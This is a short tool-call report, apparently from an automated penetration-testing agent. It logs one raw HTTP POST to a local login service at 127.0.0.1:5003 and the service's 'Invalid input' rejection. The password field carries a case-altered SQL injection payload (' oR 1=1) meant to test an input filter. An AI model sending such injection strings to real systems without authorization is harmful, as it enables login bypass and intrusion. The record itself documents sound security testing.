# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: test_password_field_filter
- **Call ID**: 3JTm5Xurz1YCbTUKBAdXLHUrtm1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    username=emp&password=emp'+oR+1%3D1+&role=employee
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:5003/login (https=false)
[info] request packet (190 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0
Content-Length: 50

username=emp&password=emp'+oR+1%3D1+&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 143ns, connect: 177.066µs, server: 4.578987ms, total: 15.59274ms
[info] response: HTTP/1.1 200 OK (body size: 71)
[info] request packet [size:190] saved to /home/djx/yakit-projects/temp/http-request-2644875373.txt
[info] response packet [size:236] saved to /home/djx/yakit-projects/temp/http-response-2284083709.txt
[info] response packet (236 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:00:49 GMT
Content-Type: application/json
Connection: close
Content-Length: 71

{
  "message": "Invalid input",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
